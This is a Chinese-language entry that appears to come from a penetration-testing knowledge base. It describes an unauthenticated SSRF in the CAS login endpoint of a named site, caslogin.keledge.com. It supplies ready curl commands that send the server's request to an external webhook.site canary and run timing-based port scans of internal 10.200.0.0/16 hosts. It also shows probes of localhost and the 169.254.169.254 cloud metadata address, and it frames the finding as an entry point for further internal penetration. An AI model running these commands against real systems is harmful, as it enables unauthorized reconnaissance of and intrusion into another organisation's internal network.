# CAS SSO 代理 hostname/port/uri SSRF 与内网探测

## 原理
CAS 登录入口的 hostname/port/uri 参数被直接拼接成服务端校验 URL：{scheme}://{hostname}:{port}/{uri}/serviceValidate，后端（phpCAS 客户端）会向该地址发起服务端 HTTP 请求，参数完全可控 → 出网 SSRF，并可对内网做端口/服务盲探测。

## 前置条件
- 无需任何认证/凭据。
- 金丝雀可用 webhook.site / Burp Collaborator / 自建端点；内网探测用时间差分盲测。

## 复现命令
```bash
# 1) 出网金丝雀：hostname 指向 webhook 端点
curl -i "https://caslogin.keledge.com/?port=443&hostname=webhook.site&uri=<webhook-token>&orgId=<orgId>&ticket=ST-CANARY-1"
# 后端会发出 GET /<webhook-token>/serviceValidate?service=...&ticket=ST-CANARY-1，来源 IP 为目标后端出口 IP

# 2) 内网端口差分探测
curl -s -o /dev/null -w '%{http_code} %{time_total}' "https://caslogin.keledge.com/?port=80&hostname=10.200.1.8&uri=cas&orgId=<orgId>&ticket=ST-INT-80"
# 端口开放 → 快速返回（如 500 / 1.66s，因非 CAS 响应）；端口过滤/关闭 → 长时间挂起或超时（如 12s）
# 可遍历 10.200.0.0/16 与常见端口
```

## 判据
- webhook 端捕获到后端发出的 serviceValidate 请求，来源 IP ≠ 我方出口 → SSRF 成立。
- 内网目标端口开放与否用响应时间差区分：开放=秒级返回（500/1.66s、1.98s），过滤=10s+ 超时。
- hostname=127.0.0.1&port=80 → 500 "CAS Authentication failed!"（本机有服务）；hostname=169.254.169.254&port=80 → 长时间挂起。

## 失败时的常见原因
- 目标出网受限（仅允许白名单 CAS 服务器）→ webhook 收不到请求。
- 内网主机防火墙静默丢弃（非 RST）→ 时间差分不明显，需多次采样对比。
- 端口开放但协议非 HTTP → 后端读响应超时/报错，需结合时间与错误文本判断。

## 价值
- 探测内网 10.200.0.0/16 服务与端口，为后续内网渗透/服务攻击定位入口。
- 与开放重定向（kb id=528）同源，但本条目为服务端出网请求（SSRF），危害更高。